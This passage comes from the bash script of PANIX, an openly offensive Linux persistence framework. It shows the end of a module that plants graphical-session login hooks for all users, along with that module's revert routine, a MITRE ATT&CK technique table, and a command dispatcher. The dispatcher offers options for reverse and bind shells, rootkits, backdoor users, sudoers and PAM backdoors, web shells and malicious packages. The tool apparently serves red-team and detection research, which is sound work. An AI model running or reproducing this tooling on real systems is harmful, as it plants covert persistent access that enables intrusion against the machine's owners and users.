			echo "[*] Deploying X11 user-level hooks (${user_hook_targets[*]})..."
			for user_home in /home/*; do
				if [[ -d "$user_home" ]]; then
					deploy_user_hooks "$user_home"
				fi
			done
		fi

	else
		# ============================================================
		# Non-root: deploy to user-level hooks
		# ============================================================

		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Running as non-root (Wayland) — deploying systemd user unit."
			echo ""
			deploy_wayland_user_unit "$HOME"
		elif [[ ${#user_hook_targets[@]} -gt 0 ]]; then
			echo "[*] Running as non-root (X11) — deploying to user-level hooks."
			echo ""
			deploy_user_hooks "$HOME"
		else
			echo "[-] No user-level session hooks detected on this system."
			echo "    Neither Wayland nor X11 hooks could be determined."
			echo "    Consider using --xdg (XDG autostart) or --dbus --session instead."
			exit 1
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	if [[ $deployed -eq 0 ]]; then
		echo "[-] Warning: No display manager hooks were found or deployed."
		echo "    Ensure a graphical desktop environment is installed."
	else
		echo "[+] X session persistence established!"
		echo "[*] Persistence triggers on the next graphical login."
		if check_root; then
			echo "[*] System-wide hooks (GDM PostLogin, Xsession.d) fire for ALL users."
		fi
		if [[ $wayland_default -eq 1 ]]; then
			echo "[*] Wayland session — using systemd user unit (graphical-session.target)."
		fi
	fi
}

# Revert Module: revert_xsession.sh
revert_graphical_session() {
	usage_revert_graphical_session() {
		echo "Usage: ./panix.sh --revert graphical-session"
		echo "Reverts any changes made by the setup_graphical_session module."
	}

	local found=0

	# ================================================================
	# Helper: revert a single user-level session hook file
	# ================================================================

	revert_user_hook() {
		local target="$1"

		if [[ -f "$target" ]] && grep -q "# PANIX" "$target" 2>/dev/null; then
			if [[ -f "${target}.bak" ]]; then
				# Restore from backup
				mv "${target}.bak" "$target"
				echo "[+] Restored from backup: $target"
			else
				# Remove the PANIX marker and the line after it (the payload)
				sed -i '/# PANIX/{N;d;}' "$target"

				# Remove any empty trailing lines
				sed -i -e :a -e '/^\n*$/{$d;N;ba' -e '}' "$target" 2>/dev/null

				# If file is now empty, remove it
				if [[ ! -s "$target" ]]; then
					rm -f "$target"
					echo "[+] Removed empty file: $target"
				else
					echo "[+] Removed PANIX lines from: $target"
				fi
			fi
			found=1
		fi
	}

	# ================================================================
	# Helper: revert Wayland systemd user unit for a single user
	# ================================================================

	revert_wayland_user_unit() {
		local home_dir="$1"
		local unit_dir="${home_dir}/.config/systemd/user"
		local wants_dir="${unit_dir}/graphical-session.target.wants"
		local unit_file="${unit_dir}/panix-graphical-session.service"
		local script_path="${home_dir}/.local/bin/panix-graphical-session.sh"

		# Remove the WantedBy symlink
		if [[ -L "${wants_dir}/panix-graphical-session.service" ]]; then
			rm -f "${wants_dir}/panix-graphical-session.service"
			echo "[+] Removed symlink: ${wants_dir}/panix-graphical-session.service"
			found=1
		fi

		# Remove the unit file
		if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
			rm -f "$unit_file"
			echo "[+] Removed systemd user unit: $unit_file"
			found=1
		fi

		# Remove the payload script
		if [[ -f "$script_path" ]] && grep -q "# PANIX" "$script_path" 2>/dev/null; then
			rm -f "$script_path"
			echo "[+] Removed payload script: $script_path"
			found=1

			# Clean up empty .local/bin/ directory
			if [[ -d "$(dirname "$script_path")" ]] && [[ -z "$(ls -A "$(dirname "$script_path")" 2>/dev/null)" ]]; then
				rmdir "$(dirname "$script_path")" 2>/dev/null
			fi
		fi

		# Clean up empty wants directory
		if [[ -d "$wants_dir" ]] && [[ -z "$(ls -A "$wants_dir" 2>/dev/null)" ]]; then
			rmdir "$wants_dir" 2>/dev/null
		fi
	}

	# Helper: revert all user-level hooks for a single user
	revert_user_all() {
		local home_dir="$1"
		# X11 hooks
		revert_user_hook "${home_dir}/.xprofile"
		revert_user_hook "${home_dir}/.xsessionrc"
		# Wayland hook
		revert_wayland_user_unit "$home_dir"
	}

	# ================================================================
	# Step 1: Remove /etc/X11/Xsession.d/ drop-in
	# ================================================================

	if [[ -f /etc/X11/Xsession.d/99panix ]]; then
		rm -f /etc/X11/Xsession.d/99panix
		echo "[+] Removed Xsession.d drop-in: /etc/X11/Xsession.d/99panix"
		found=1
	fi

	# ================================================================
	# Step 2: Revert GDM PostLogin script
	# ================================================================

	local gdm_postlogin_dirs=(
		"/etc/gdm3/PostLogin"
		"/etc/gdm/PostLogin"
	)

	for gdm_dir in "${gdm_postlogin_dirs[@]}"; do
		local gdm_script="${gdm_dir}/Default"
		if [[ -f "$gdm_script" ]] && grep -q "# PANIX" "$gdm_script" 2>/dev/null; then
			if [[ -f "${gdm_script}.bak" ]]; then
				# Restore from backup (we injected into an existing script)
				mv "${gdm_script}.bak" "$gdm_script"
				echo "[+] Restored GDM PostLogin from backup: $gdm_script"
			else
				# We created this script — remove it entirely
				rm -f "$gdm_script"
				echo "[+] Removed GDM PostLogin script: $gdm_script"
			fi
			found=1
		fi
	done

	# ================================================================
	# Step 3: Remove LightDM drop-in config and script
	# ================================================================

	local lightdm_conf="/etc/lightdm/lightdm.conf.d/99-panix.conf"
	local lightdm_script="/usr/local/bin/panix-graphical-session.sh"

	if [[ -f "$lightdm_conf" ]] && grep -q "# PANIX" "$lightdm_conf" 2>/dev/null; then
		rm -f "$lightdm_conf"
		echo "[+] Removed LightDM drop-in config: $lightdm_conf"
		found=1
	fi

	if [[ -f "$lightdm_script" ]] && grep -q "# PANIX" "$lightdm_script" 2>/dev/null; then
		rm -f "$lightdm_script"
		echo "[+] Removed LightDM session-setup-script: $lightdm_script"
		found=1
	fi

	# ================================================================
	# Step 4: Revert SDDM Xsetup script
	# ================================================================

	local sddm_xsetup="/usr/share/sddm/scripts/Xsetup"
	if [[ -f "$sddm_xsetup" ]] && grep -q "# PANIX" "$sddm_xsetup" 2>/dev/null; then
		if [[ -f "${sddm_xsetup}.bak" ]]; then
			mv "${sddm_xsetup}.bak" "$sddm_xsetup"
			echo "[+] Restored SDDM Xsetup from backup: $sddm_xsetup"
		else
			sed -i '/# PANIX/{N;d;}' "$sddm_xsetup"
			echo "[+] Removed PANIX lines from SDDM Xsetup: $sddm_xsetup"
		fi
		found=1
	fi

	# ================================================================
	# Step 5: Revert user-level hooks for all users
	# ================================================================
	# We always check X11 hooks (.xprofile, .xsessionrc) AND the
	# Wayland systemd user unit, regardless of current session type,
	# because the system may have changed since the artifacts were deployed.

	if check_root; then
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_user_all "$user_home"
			fi
		done
		# Also check root's home
		revert_user_all "/root"
	else
		revert_user_all "$HOME"
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX X session persistence artifacts found."
	else
		echo "[+] X session persistence reverted."
	fi

	return 0
}

display_mitre_matrix() {
	echo -e "\n\033[1;34mMITRE ATT&CK Matrix - Persistence Techniques Supported by PANIX\033[0m\n"
	printf "%-25s %-40s %-15s %-40s %-20s %-70s\n" "Persistence Method" "Technique Name" "Technique ID" "Sub-technique Name" "Sub-technique ID" "URL"
	printf "%-25s %-40s %-15s %-40s %-20s %-70s\n" "-------------------" "--------------" "-------------" "-----------------" "---------------" "---------------------------------------------"

	printf "%-25s %-40s %-15s %-40s %-20s %-70s\n" \
		"--at" "Scheduled Task" "T1053" "At" "T1053.002" "https://attack.mitre.org/techniques/T1053/002" \
		"--acpi" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--audit" "Event Triggered Execution" "T1546" "Audit Daemon Plugin" "T1546" "https://attack.mitre.org/techniques/T1546" \
		"--authorized-keys" "Account Manipulation" "T1098" "SSH Authorized Keys" "T1098.004" "https://attack.mitre.org/techniques/T1098/004" \
		"--backdoor-user" "Create Account" "T1136" "Local Account" "T1136.001" "https://attack.mitre.org/techniques/T1136/001" \
		"--backdoor-system-user" "Account Manipulation" "T1098" "SSH Authorized Keys" "T1098.004" "https://attack.mitre.org/techniques/T1098/004" \
		"--alternatives" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--auto-completion" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--bash-completion" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--bash-env" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--bind-shell" "Command and Scripting Interpreter" "T1059" "Unix Shell" "T1059.004" "https://attack.mitre.org/techniques/T1059/004" \
		"--ca-cert" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--cap" "Abuse Elevation Control Mechanism" "T1548" "N/A" "N/A" "https://attack.mitre.org/techniques/T1548" \
		"--core-pattern" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--create-user" "Create Account" "T1136" "Local Account" "T1136.001" "https://attack.mitre.org/techniques/T1136/001" \
		"--cron" "Scheduled Task" "T1053" "Cron" "T1053.003" "https://attack.mitre.org/techniques/T1053/003" \
		"--cups" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--dbus" "Create or Modify System Process" "T1543" "N/A" "N/A" "https://attack.mitre.org/techniques/T1543" \
		"--dhcp" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--dpkg-hooks" "Event Triggered Execution" "T1546" "Installer Packages" "T1546.016" "https://attack.mitre.org/techniques/T1546/016" \
		"--ebpf" "Traffic Signaling" "T1205" "Port Knocking" "T1205.001" "https://attack.mitre.org/techniques/T1205/001" \
		"--fstab" "Boot or Logon Initialization Scripts" "T1037" "N/A" "N/A" "https://attack.mitre.org/techniques/T1037" \
		"--generator" "Create or Modify System Process" "T1543" "Systemd Service" "T1543.002" "https://attack.mitre.org/techniques/T1543/002" \
		"--git" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--graphical-session" "Boot or Logon Initialization Scripts" "T1037" "N/A" "N/A" "https://attack.mitre.org/techniques/T1037" \
		"--grub" "Pre-OS Boot" "T1542" "N/A" "N/A" "https://attack.mitre.org/techniques/T1542" \
		"--hwcaps" "Hijack Execution Flow" "T1574" "Dynamic Linker Hijacking" "T1574.006" "https://attack.mitre.org/techniques/T1574/006" \
		"--ifupdown" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--initd" "Boot or Logon Initialization Scripts" "T1037" "N/A" "N/A" "https://attack.mitre.org/techniques/T1037" \
		"--inputrc" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--initramfs" "Pre-OS Boot" "T1542" "N/A" "N/A" "https://attack.mitre.org/techniques/T1542" \
		"--kernel-hook" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--ld-audit" "Hijack Execution Flow" "T1574" "Dynamic Linker Hijacking" "T1574.006" "https://attack.mitre.org/techniques/T1574/006" \
		"--ld-preload" "Hijack Execution Flow" "T1574" "Dynamic Linker Hijacking" "T1574.006" "https://attack.mitre.org/techniques/T1574/006" \
		"--less" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--lkm" "Boot or Logon Autostart Execution" "T1547" "Kernel Modules and Extensions" "T1547.006" "https://attack.mitre.org/techniques/T1547/006" \
		"--logrotate" "Scheduled Task/Job" "T1053" "N/A" "N/A" "https://attack.mitre.org/techniques/T1053" \
		"--malicious-container" "Escape to Host" "T1610" "N/A" "N/A" "https://attack.mitre.org/techniques/T1610" \
		"--modprobe" "Boot or Logon Autostart Execution" "T1547" "Kernel Modules and Extensions" "T1547.006" "https://attack.mitre.org/techniques/T1547/006" \
		"--modprobe-sysctl" "Boot or Logon Autostart Execution" "T1547" "Kernel Modules and Extensions" "T1547.006" "https://attack.mitre.org/techniques/T1547/006" \
		"--malicious-package" "Event Triggered Execution" "T1546" "Installer Packages" "T1546.016" "https://attack.mitre.org/techniques/T1546/016" \
		"--motd" "Boot or Logon Initialization Scripts" "T1037" "N/A" "N/A" "https://attack.mitre.org/techniques/T1037" \
		"--needrestart" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--network-manager" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--nss" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--package-manager" "Event Triggered Execution" "T1546" "Installer Packages" "T1546.016" "https://attack.mitre.org/techniques/T1546/016" \
		"--pam" "Modify Authentication Process" "T1556" "Pluggable Authentication Modules" "T1556.003" "https://attack.mitre.org/techniques/T1556/003" \
		"--passwd-user" "Account Manipulation" "T1098" "N/A" "N/A" "https://attack.mitre.org/techniques/T1098" \
		"--password-change" "Account Manipulation" "T1098" "N/A" "N/A" "https://attack.mitre.org/techniques/T1098" \
		"--polkit" "Modify Authentication Process" "T1556" "N/A" "N/A" "https://attack.mitre.org/techniques/T1556/" \
		"--python-pth" "Event Triggered Execution" "T1546" "Python Startup Hooks" "T1546.018" "https://attack.mitre.org/techniques/T1546/018" \
		"--rc-local" "Boot or Logon Initialization Scripts" "T1037" "RC Scripts" "T1037.004" "https://attack.mitre.org/techniques/T1037/004" \
		"--reverse-shell" "Command and Scripting Interpreter" "T1059" "Unix Shell" "T1059.004" "https://attack.mitre.org/techniques/T1059/004" \
		"--rootkit" "Rootkit" "T1014" "N/A" "N/A" "https://attack.mitre.org/techniques/T1014" \
		"--rsyslog" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--shadow-suid" "Abuse Elevation Control Mechanism" "T1548" "Setuid and Setgid" "T1548.001" "https://attack.mitre.org/techniques/T1548/001" \
		"--shell-profile" "Event Triggered Execution" "T1546" "Unix Shell Configuration Modification" "T1546.004" "https://attack.mitre.org/techniques/T1546/004" \
		"--skel" "Event Triggered Execution" "T1546" "Unix Shell Configuration Modification" "T1546.004" "https://attack.mitre.org/techniques/T1546/004" \
		"--ssh-key" "Account Manipulation" "T1098" "SSH Authorized Keys" "T1098.004" "https://attack.mitre.org/techniques/T1098/004" \
		"--sshd-opts" "Account Manipulation" "T1098" "SSH Authorized Keys" "T1098.004" "https://attack.mitre.org/techniques/T1098/004" \
		"--sshrc" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--sudo-plugin" "Abuse Elevation Control Mechanism" "T1548" "Sudo and Sudo Caching" "T1548.003" "https://attack.mitre.org/techniques/T1548/003" \
		"--sudoers" "Abuse Elevation Control Mechanism" "T1548" "Sudo and Sudo Caching" "T1548.003" "https://attack.mitre.org/techniques/T1548/003" \
		"--suid" "Abuse Elevation Control Mechanism" "T1548" "Setuid and Setgid" "T1548.001" "https://attack.mitre.org/techniques/T1548/001" \
		"--system-binary" "Compromise Host Software Binary" "T1554" "N/A" "N/A" "https://attack.mitre.org/techniques/T1554" \
		"--system-sleep" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--systemd" "Create or Modify System Process" "T1543" "Systemd Service" "T1543.002" "https://attack.mitre.org/techniques/T1543/002" \
		"--systemd-dropin" "Create or Modify System Process" "T1543" "Systemd Service" "T1543.002" "https://attack.mitre.org/techniques/T1543/002" \
		"--systemd-path" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--systemd-shutdown" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--systemd-socket" "Traffic Signaling" "T1205" "Socket Filters" "T1205.002" "https://attack.mitre.org/techniques/T1205/002" \
		"--tcp-wrappers" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--tmpfiles" "Boot or Logon Initialization Scripts" "T1037" "N/A" "N/A" "https://attack.mitre.org/techniques/T1037" \
		"--udev" "Event Triggered Execution" "T1546" "Udev Rules" "T1546.017" "https://attack.mitre.org/techniques/T1546/017" \
		"--user-env-generator" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--vim-plugin" "Event Triggered Execution" "T1546" "N/A" "N/A" "https://attack.mitre.org/techniques/T1546" \
		"--web-shell" "Server Software Component" "T1505" "Web Shell" "T1505.003" "https://attack.mitre.org/techniques/T1505/003" \
		"--xdg" "Boot or Logon Autostart Execution" "T1547" "XDG Autostart Entries" "T1547.013" "https://attack.mitre.org/techniques/T1547/013" \
	
	echo -e "\n\033[1;32mLegend:\033[0m"
	echo "Technique: High-level MITRE ATT&CK technique."
	echo "Sub-Technique: Specific sub-technique under a high-level technique."
	echo "N/A: No specific sub-technique defined for this method."
	echo "URL: Link to the official MITRE ATT&CK page for further details."
	echo ""
}

# Main script logic
# Only source modules dynamically if the script is executed directly
if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
	MODULES_DIR="$(dirname "${BASH_SOURCE[0]}")/modules"
	for module in "$MODULES_DIR"/*.sh; do
		if [[ -f $module ]]; then
			source "$module"
		fi
	done
fi

main() {
	local QUIET=0

	if [[ $# -eq 0 ]]; then
		if [[ $QUIET -ne 1 ]]; then
			print_banner
		fi
		if check_root; then
			usage_root
		else
			usage_user
		fi
		exit 0
	fi

	# Parse command line arguments
	while [[ "$1" != "" ]]; do
		case $1 in
			-q | --quiet )
				QUIET=1
				;;
			-h | --help )
				if check_root; then
					usage_root
				else
					usage_user
				fi
				exit
				;;
			--mitre-matrix )
				display_mitre_matrix
				exit
				;;
			--alternatives )
				shift
				setup_alternatives "$@"
				exit
				;;
		--bash-completion )
			shift
			setup_bash_completion "$@"
			exit
			;;
		--bash-env )
			shift
			setup_bash_env "$@"
			exit
			;;
			--auto-completion )
				shift
				setup_auto_completion "$@"
				exit
				;;
			--at )
				shift
				setup_at "$@"
				exit
				;;
			--audit )
				shift
				setup_audit "$@"
				exit
				;;
			--acpi )
				shift
				setup_acpi "$@"
				exit
				;;
			--authorized-keys )
				shift
				setup_authorized_keys "$@"
				exit
				;;
			--backdoor-system-user )
				shift
				setup_backdoor_system_user "$@"
				exit
				;;
			--backdoor-user )
				shift
				setup_backdoor_user "$@"
				exit
				;;
			--bind-shell )
				shift
				setup_bind_shell "$@"
				exit
				;;
			--ca-cert )
				shift
				setup_ca_cert_hook "$@"
				exit
				;;
			--cap )
				shift
				setup_cap_backdoor "$@"
				exit
				;;
			--create-user )
				shift
				setup_create_new_user "$@"
				exit
				;;
		--core-pattern )
			shift
			setup_core_pattern "$@"
			exit
			;;
		--cron )
			shift
			setup_cron "$@"
			exit
			;;
		--cups )
			shift
			setup_cups "$@"
			exit
			;;
		--dbus )
			shift
			setup_dbus "$@"
			exit
			;;
		--dhcp )
			shift
			setup_dhcp "$@"
			exit
			;;
		--dpkg-hooks )
			shift
			setup_dpkg_hooks "$@"
			exit
			;;
		--ebpf )
				shift
				setup_ebpf "$@"
				exit
				;;
			--fstab )
				shift
				setup_fstab "$@"
				exit
				;;
			--generator )
				shift
				setup_generator_persistence "$@"
				exit
				;;
			--git )
				shift
				setup_git_persistence "$@"
				exit
				;;
			--graphical-session )
				shift
				setup_graphical_session "$@"
				exit
				;;
			--grub )
				shift
				setup_grub "$@"
				exit
				;;
			--hwcaps )
				shift
				setup_hwcaps "$@"
				exit
				;;
			--ifupdown )
				shift
				setup_ifupdown "$@"
				exit
				;;
			--initd )
				shift
				setup_initd_backdoor "$@"
				exit
				;;
			--kernel-hook )
				shift
				setup_kernel_hook "$@"
				exit
				;;
			--inputrc )
				shift
				setup_inputrc "$@"
				exit
				;;
			--initramfs )
				shift
				setup_initramfs "$@"
				exit
				;;
			--ld-audit )
				shift
				setup_ld_audit "$@"
				exit
				;;
			--ld-preload )
				shift
				setup_ld_preload_backdoor "$@"
				exit
				;;
			--less )
				shift
				setup_less "$@"
				exit
				;;
			--lkm )
				shift
				setup_lkm_backdoor "$@"
				exit
				;;
			--logrotate )
				shift
				setup_logrotate "$@"
				exit
				;;
			--modprobe )
				shift
				setup_modprobe "$@"
				exit
				;;
			--modprobe-sysctl )
				shift
				setup_modprobe_sysctl "$@"
				exit
				;;
			--malicious-container )
				shift
				setup_malicious_docker_container "$@"
				exit
				;;
			--malicious-package )
				shift
				setup_malicious_package "$@"
				exit
				;;
			--motd )
				shift
				setup_motd_backdoor "$@"
				exit
				;;
		--needrestart )
			shift
			setup_needrestart "$@"
			exit
			;;
		--network-manager )
			shift
			setup_network_manager "$@"
			exit
			;;
		--nss )
				shift
				setup_nss "$@"
				exit
				;;
			--package-manager )
				shift
				setup_package_manager_persistence "$@"
				exit
				;;
			--pam )
				shift
				setup_pam_persistence "$@"
				exit
				;;
			--passwd-user )
				shift
				setup_passwd_user "$@"
				exit
				;;
			--password-change )
				shift
				setup_password_change "$@"
				exit
				;;
			--polkit )
				shift
				setup_polkit "$@"
				exit
				;;
			--python-pth )
				shift
				setup_python_pth "$@"
				exit
				;;
			--rc-local )
				shift
				setup_rc_local_backdoor "$@"
				exit
				;;
			--reverse-shell )
				shift
				setup_reverse_shell "$@"
				exit
				;;
			--rsyslog )
				shift
				setup_rsyslog "$@"
				exit
				;;
			--rootkit )
				shift
				setup_rootkit "$@"
				exit
				;;
			--shell-profile )
				shift
				setup_shell_profile "$@"
				exit
				;;
			--skel )
				shift
				setup_skel "$@"
				exit
				;;
			--shadow-suid )
				shift
				setup_shadow_suid "$@"
				exit
				;;
			--ssh-key )
				shift
				setup_ssh_key "$@"
				exit
				;;
			--sshd-opts )
				shift
				setup_sshd_opts "$@"
				exit
				;;
			--sshrc )
				shift
				setup_sshrc "$@"
				exit
				;;
			--sudo-plugin )
				shift
				setup_sudo_plugin "$@"
				exit
				;;
			--sudoers )
				shift
				setup_sudoers_backdoor "$@"
				exit
				;;
			--suid )
				shift
				setup_suid_backdoor "$@"
				exit
				;;
			--system-binary )
				shift
				setup_system_binary_backdoor "$@"
				exit
				;;
			--systemd )
				shift
				setup_systemd "$@"
				exit
				;;
			--systemd-dropin )
				shift
				setup_systemd_dropin "$@"
				exit
				;;
			--systemd-path )
				shift
				setup_systemd_path "$@"
				exit
				;;
		--system-sleep )
			shift
			setup_system_sleep "$@"
			exit
			;;
		--systemd-shutdown )
			shift
			setup_systemd_shutdown "$@"
			exit
			;;
		--systemd-socket )
			shift
			setup_systemd_socket "$@"
			exit
			;;
		--tcp-wrappers )
			shift
			setup_tcp_wrappers "$@"
			exit
			;;
		--tmpfiles )
				shift
				setup_tmpfiles "$@"
				exit
				;;
		--udev )
			shift
			setup_udev "$@"
			exit
			;;
		--user-env-generator )
			shift
			setup_user_env_generator "$@"
			exit
			;;
		--vim-plugin )
			shift
			setup_vim_plugin "$@"
			exit
			;;
		--web-shell )
				shift
				setup_web_shell "$@"
				exit
				;;
			--xdg )
				shift
				setup_xdg "$@"
				exit
				;;
			--revert )
				shift
				if [[ -z $1 ]]; then
					echo "Error: Missing module name. Use '--revert all' to revert all modules or specify a module name."
					echo ""
					echo "Example 1: ./panix.sh --revert malicious-package"
					echo "Example 2: ./panix.sh --revert all"
					echo "Example 3: ./panix.sh --revert-all"
					echo ""
					echo "Modules: all, acpi, alternatives, at, audit, auto-completion, authorized-keys, backdoor-user, bash-completion, bash-env, bind-shell, ca-cert, cap, core-pattern, create-user, cron, cups, dbus, dhcp, dpkg-hooks, ebpf, fstab, malicious-container, generator, git, hwcaps, ifupdown, initd, inputrc, kernel-hook, ld-audit, ld-preload, less, lkm, logrotate, malicious-package, modprobe, modprobe-sysctl, motd, needrestart, nss, package-manager, pam, passwd-user, password-change, polkit, python-pth, rc-local, rootkit, rsyslog, shadow-suid, shell-profile, skel, ssh-key, sshd-opts, sshrc, sudo-plugin, sudoers, suid, system-binary, system-sleep, systemd, systemd-dropin, systemd-path, systemd-shutdown, systemd-socket, tcp-wrappers, tmpfiles, udev, user-env-generator, vim-plugin, xdg, graphical-session"
					echo ""
					exit 1
				fi

				# Check if "all" is specified
				if [[ "$1" == "all" ]]; then
					echo "[+] Running full reversion with --revert-all..."
					revert_all
					exit
				fi

				# Replace hyphens with underscores for function names
				MODULE_NAME="revert_${1//-/_}"

				if type "$MODULE_NAME" &>/dev/null; then
					echo ""
					echo "################## [+] Reverting $1 module... "##################
					echo ""
					$MODULE_NAME  # Execute the function
				else
					echo ""
					echo "Error: Revert function for module '$1' not found."
					echo ""
					exit 1
				fi
				exit
				;;
			--revert-all )
				revert_all
				exit
				;;
			* )
				echo "Invalid option: $1"
				if check_root; then
					usage_root
				else
					usage_user
				fi
				exit 1
		esac
		shift
	done

	# Print banner unless in quiet mode
	if [[ $QUIET -ne 1 ]]; then
		print_banner
	fi

	# Show the usage menu if no specific command is given
	if check_root; then
		usage_root
	else
		usage_user
	fi
}

main "$@"
